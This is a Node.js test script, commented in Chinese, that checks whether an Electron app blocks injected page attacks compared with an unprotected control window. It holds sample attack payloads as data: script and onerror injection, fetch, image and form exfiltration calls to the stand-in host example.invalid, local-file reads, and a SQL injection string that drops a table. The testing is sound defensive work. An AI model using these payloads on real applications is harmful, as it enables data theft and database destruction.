/**
 * 页面安全检查：启动真实的应用，在页面里模拟攻击，看有没有被拦下（项目报告 3.4 节的依据）。
 *
 * 怎么运行
 *   npm run build && node scripts/security-check.mjs
 *
 * 做法
 *   1. 用临时数据目录启动 out/ 里构建好的应用，从只开在本机的调试端口连进主窗口和桌面窗口，执行 ATTACKS；
 *   2. 同时启动一个没有任何防护的空白窗口（对照）跑同样的 ATTACKS。对照里得手、应用里被拦下，这一项才算数；
 *   3. 另有三项只在应用里试：回复里的 HTML、任务名里的 SQL、明文的模型地址。
 * 攻击脚本是从调试端口直接放进页面的，等于假定“已经有恶意脚本在页面里运行”，看它还能做到什么。
 * 外部地址一律用 example.invalid（保留域名，解析不到），不会连到真的网站；不碰正式数据，跑完删掉临时目录。
 * “打开新窗口”只用本机文件试：网页链接（http、https）按设计交给系统浏览器打开，这里不去弹浏览器。
 *
 * 输出   evidence/security/check_<平台>.json：每一项试了什么、两个窗口拦没拦下、对照得没得手
 * 全部拦下退出码 0，有没拦下的退出码 1。
 */
import { spawn } from 'node:child_process'
import { existsSync, mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { createRequire } from 'node:module'
import { DatabaseSync } from 'node:sqlite'
import { tmpdir } from 'node:os'
import { dirname, join, resolve } from 'node:path'
import { fileURLToPath, pathToFileURL } from 'node:url'

const root = resolve(dirname(fileURLToPath(import.meta.url)), '..')
const require = createRequire(import.meta.url)
const electron = require('electron')
const sleep = (ms) => new Promise((r) => setTimeout(r, ms))
const EXT = 'https://example.invalid/'

const tmp = mkdtempSync(join(tmpdir(), 'gsd-security-'))
const local = (name, text) => (writeFileSync(join(tmp, name), text), pathToFileURL(join(tmp, name)).href)
const FILES = {
  secret: local('secret.txt', 'SECRET-42'),
  script: local('other.js', 'window.__hit = 1'),
  page: local('other.html', '<!doctype html><title>other</title>'),
}

/** 页面里用的两个小工具 */
function helpers() {
  /** 做一件事，看里面的脚本有没有运行起来 */
  window.__ran = async (act) => {
    window.__hit = 0
    act()
    await new Promise((r) => setTimeout(r, 300))
    return window.__hit === 1
  }
  /** 做一件会连外部网站的事：收到“被内容安全策略拦下”的通知是 false，没拦（请求放出去了）是 true */
  window.__letOut = (act) =>
    new Promise((ok) => {
      const on = (e) => String(e.blockedURI).includes('example.invalid') && done(false)
      const done = (v) => (removeEventListener('securitypolicyviolation', on), ok(v))
      addEventListener('securitypolicyviolation', on)
      setTimeout(() => done(true), 600)
      act()
    })
}

/** run：在页面里执行，返回 true = 得手；leave：执行以后看页面有没有被带走。control: false 的对照里没有这一项 */
const ATTACKS = [
  { group: '外来内容', name: '插入一段脚本', run: () => window.__ran(() => document.body.append(Object.assign(document.createElement('script'), { textContent: 'window.__hit = 1' }))) },
  { group: '外来内容', name: '在图片的出错事件里带脚本', run: () => window.__ran(() => document.body.append(Object.assign(document.createElement('div'), { innerHTML: '<img src="data:," onerror="window.__hit = 1">' }))) },
  { group: '外来内容', name: '把一段文字当代码执行', run: () => window.__ran(() => { try { (0, eval)('window.__hit = 1') } catch { /* 被拦下 */ } }) },
  { group: '外来内容', name: '加载外部网站的脚本', run: (a) => window.__letOut(() => document.body.append(Object.assign(document.createElement('script'), { src: a.ext + 'x.js' }))) },
  { group: '外来内容', name: '嵌入外部网页', run: (a) => window.__letOut(() => document.body.append(Object.assign(document.createElement('iframe'), { src: a.ext + 'frame' }))) },
  { group: '带出数据', name: '向外部网站发请求', run: (a) => window.__letOut(() => void fetch(a.ext + 'fetch', { method: 'POST', mode: 'no-cors', body: 'data' }).catch(() => {})) },
  { group: '带出数据', name: '用图片地址带出数据', run: (a) => window.__letOut(() => (new Image().src = a.ext + 'i?d=data')) },
  { group: '带出数据', name: '把表单提交到外部网站', leave: (a) => { const f = Object.assign(document.createElement('form'), { method: 'post', action: a.ext + 'form' }); document.body.append(f); f.submit() } },
  { group: '带出数据', name: '把页面换成外部网站', leave: (a) => { location.href = a.ext + 'nav' } },
  { group: '带出数据', name: '在应用里打开新窗口', open: true },
  { group: '碰到电脑', name: '调用 Node.js', run: () => typeof require !== 'undefined' || typeof process !== 'undefined' },
  { group: '碰到电脑', name: '调用没有登记的通道', control: false, run: () => window.gsd.invoke('fs:readFile', 'x').then(() => true, (e) => !/没有这个通道/.test(e.message)) },
  { group: '碰到电脑', name: '读本机的其他文件', run: (a) => fetch(a.files.secret).then((r) => r.text()).then((t) => t === 'SECRET-42', () => false) },
  { group: '碰到电脑', name: '运行本机其他位置的脚本', run: (a) => window.__ran(() => document.body.append(Object.assign(document.createElement('script'), { src: a.files.script }))) },
  { group: '碰到电脑', name: '把页面换成本机的其他网页', leave: (a) => { location.href = a.files.page } },
]

/** 启动 Electron，返回调试端口上的页面列表 */
async function launch(args, env = {}) {
  const child = spawn(electron, ['--remote-debugging-port=0', ...args], { env: { ...process.env, ...env }, stdio: ['ignore', 'ignore', 'pipe'] })
  const port = await new Promise((ok, no) => {
    let text = ''
    const timer = setTimeout(() => no(new Error('应用没有启动起来')), 20000)
    child.stderr.on('data', (d) => {
      const m = /DevTools listening on ws:\/\/127\.0\.0\.1:(\d+)\//.exec((text += d))
      if (m) (clearTimeout(timer), ok(m[1]))
    })
  })
  const pages = async () => (await (await fetch(`http://127.0.0.1:${port}/json/list`)).json()).filter((t) => t.type === 'page')
  const stop = async () => {
    const gone = new Promise((r) => child.once('exit', r))
    child.kill()
    if ((await Promise.race([gone.then(() => 'exit'), sleep(5000)])) !== 'exit') child.kill('SIGKILL')
  }
  return { pages, stop }
}

/** 等到有符合条件的页面，连上去；evaluate(函数, 参数) 在页面里执行 */
async function attach(app, match) {
  let target
  for (const end = Date.now() + 15000; !target && Date.now() < end; await sleep(150)) target = (await app.pages()).find((t) => match(t.url))
  if (!target) throw new Error('没有找到要检查的窗口')
  const ws = new WebSocket(target.webSocketDebuggerUrl)
  await new Promise((ok, no) => ((ws.onopen = ok), (ws.onerror = () => no(new Error('连不上页面')))))
  const waiting = new Map()
  let id = 0
  ws.onmessage = (e) => {
    const m = JSON.parse(e.data)
    waiting.get(m.id)?.(m)
    waiting.delete(m.id)
  }
  const send = (method, params = {}) =>
    new Promise((ok, no) => {
      waiting.set(++id, (m) => (m.error ? no(new Error(m.error.message)) : ok(m.result)))
      ws.send(JSON.stringify({ id, method, params }))
    })
  // allowUnsafeEvalBlockedByCSP: false —— 不设的话调试端口会放行 eval，测不出策略
  const evaluate = async (fn, arg) => {
    const r = await send('Runtime.evaluate', { expression: `(${fn})(${JSON.stringify(arg ?? null)})`, awaitPromise: true, returnByValue: true, allowUnsafeEvalBlockedByCSP: false })
    if (r.exceptionDetails) throw new Error(r.exceptionDetails.exception?.description ?? r.exceptionDetails.text)
    return r.result.value
  }
  const until = async (fn, arg) => {
    for (const end = Date.now() + 15000; Date.now() < end; await sleep(150)) if (await evaluate(fn, arg).catch(() => false)) return
    throw new Error('页面没有准备好')
  }
  return { send, evaluate, until }
}

/** 在一个窗口里把 ATTACKS 跑一遍，返回 { hits: { 名字: 得手了没有 }, bridged: 换过去的网页能不能调用应用的通道 } */
async function attack(app, match, isApp) {
  const page = await attach(app, match)
  const ready = () => page.until((needBridge) => document.readyState === 'complete' && document.body && (!needBridge || !!window.gsd), isApp)
  await ready()
  const arg = { ext: EXT, files: FILES }
  const home = await page.evaluate(() => location.href)
  const out = {}
  let bridged = false
  for (const a of ATTACKS) {
    if (!isApp && a.control === false) continue
    await page.evaluate(helpers)
    if (a.run) out[a.name] = await page.evaluate(a.run, arg)
    else if (a.open) {
      await page.evaluate((x) => void window.open(x.files.secret), arg)
      await sleep(700)
      out[a.name] = (await app.pages()).some((t) => t.url.endsWith('secret.txt'))
    } else {
      await page.evaluate(a.leave, arg).catch(() => {})
      await sleep(700)
      const now = await page.evaluate(() => location.href).catch(() => '')
      out[a.name] = now !== home
      if (now === home) continue
      if (isApp) bridged ||= await page.evaluate(() => (window.gsd ? window.gsd.invoke('todo:tasks').then(() => true, () => false) : false)).catch(() => false)
      await page.send('Page.navigate', { url: home })
      await sleep(300)
      await ready()
    }
  }
  return { hits: out, bridged }
}

/** 只在应用里有的三项 */
async function appOnly(app) {
  const page = await attach(app, (u) => u.includes('index.html') && !u.includes('#/desktop'))
  const out = []
  const db = new DatabaseSync(join(tmp, 'data', 'gongshengdao.db'))
  const tables = () => db.prepare("SELECT count(*) AS n FROM sqlite_master WHERE type = 'table' AND name NOT LIKE 'sqlite_%'").get().n

  const before = tables()
  const title = "作业'); DROP TABLE task; --"
  const got = await page.evaluate(async (t) => {
    await window.gsd.invoke('todo:saveTask', { title: t, kind: 'flexible', estimateMin: 30 })
    return (await window.gsd.invoke('todo:tasks')).map((x) => x.title ?? x.task?.title)
  }, title)
  out.push({ name: '任务名里带 SQL 语句', ok: got.includes(title) && tables() === before, detail: `原样存下，数据库仍是 ${tables()} 张表` })

  const refused = await page.evaluate(async (u) => {
    const { config } = await window.gsd.invoke('model:getConfig')
    return window.gsd.invoke('model:setConfig', { ...config, deepseek: { ...config.deepseek, baseUrl: u } }).then(() => '', (e) => e.message)
  }, 'http://example.invalid/v1')
  out.push({ name: '把模型地址改成明文的 http', ok: /https/.test(refused), detail: refused.replace(/^.*Error: /, '') })

  const evil = '你好<img src="data:," onerror="window.__chat = 1"><script>window.__chat = 1</script>'
  db.prepare("INSERT INTO chat_message (persona, role, content, created_at) VALUES ('elaina', 'assistant', ?, ?)").run(evil, Date.now())
  db.close()
  await page.evaluate(() => window.gsd.invoke('onboarding:finish', true).then(() => void (location.hash = '#/')))
  await page.send('Page.reload')
  await page.until((t) => [...document.querySelectorAll('.bubble')].some((b) => b.textContent.includes(t)), evil)
  const shown = await page.evaluate((t) => {
    const b = [...document.querySelectorAll('.bubble')].find((x) => x.textContent.includes(t))
    return { tags: b.querySelectorAll('img, script').length, ran: window.__chat === 1 }
  }, evil)
  out.push({ name: '人物的回复里带 HTML 和脚本', ok: shown.tags === 0 && !shown.ran, detail: '整段当文字显示，没有生成图片和脚本' })
  return out
}

let app, control
try {
  if (!existsSync(join(root, 'out', 'main', 'index.js'))) throw new Error('还没有构建，先运行 npm run build')
  local('package.json', '{ "name": "control", "main": "main.js" }')
  local('blank.html', '<!doctype html><title>blank</title><body>对照')
  local('main.js', `const { app, BrowserWindow } = require('electron')
app.whenReady().then(() => new BrowserWindow({ width: 480, height: 300, webPreferences: { nodeIntegration: true, contextIsolation: false, sandbox: false } }).loadFile('blank.html'))`)
  ;[app, control] = await Promise.all([
    launch([root], { GSD_USER_DATA: join(tmp, 'data'), GSD_DESKTOP: 'window', GSD_WATCHDOG: '0', GSD_MEDIA_DIR: join(tmp, 'nomedia') }),
    launch([tmp]),
  ])
  const [main, desktop, bare] = await Promise.all([
    attack(app, (u) => u.includes('index.html') && !u.includes('#/desktop'), true),
    attack(app, (u) => u.includes('#/desktop'), true),
    attack(control, (u) => u.endsWith('blank.html'), false),
  ])
  const word = (hit) => (hit === undefined ? '不适用' : hit ? '得手' : '拦下')
  const checks = ATTACKS.map(({ group, name }) => {
    const [m, d, b] = [main, desktop, bare].map((w) => w.hits[name])
    return { group, name, main: word(m), desktop: word(d), control: word(b), ok: !m && !d && b !== false }
  })
  if (main.bridged || desktop.bridged) checks.at(-1).detail = '换过去的网页还能调用应用的通道'
  const extra = await appOnly(app)
  const all = [...checks, ...extra]
  const result = {
    at: new Date().toISOString(),
    platform: process.platform,
    electron: require('electron/package.json').version,
    ok: all.every((c) => c.ok),
    summary: `${all.length} 项，拦下 ${all.filter((c) => c.ok).length} 项`,
    note: 'main / desktop 是应用的主窗口和桌面窗口，control 是没有防护的空白窗口；ok = 两个窗口都拦下、而且对照里得手。网页链接（http、https）按设计交给系统浏览器打开，不在“在应用里打开新窗口”这一项里',
    checks,
    appOnly: extra,
  }
  const file = join(root, 'evidence', 'security', `check_${process.platform}.json`)
  mkdirSync(dirname(file), { recursive: true })
  writeFileSync(file, JSON.stringify(result, null, 2) + '\n')
  for (const c of checks) console.log(`${c.ok ? '通过' : '没过'}  ${c.group}  ${c.name}：主窗口${c.main}、桌面窗口${c.desktop}、对照${c.control}${c.detail ? `（${c.detail}）` : ''}`)
  for (const c of extra) console.log(`${c.ok ? '通过' : '没过'}  应用  ${c.name}：${c.detail}`)
  console.log(`${result.summary} → evidence/security/check_${process.platform}.json`)
  process.exitCode = result.ok ? 0 : 1
} catch (e) {
  console.error('检查没有做完：', e instanceof Error ? e.message : e)
  process.exitCode = 1
} finally {
  await Promise.all([app?.stop(), control?.stop()])
  rmSync(tmp, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 }) // Windows 上文件可能还被占用一会儿
}
process.exit()
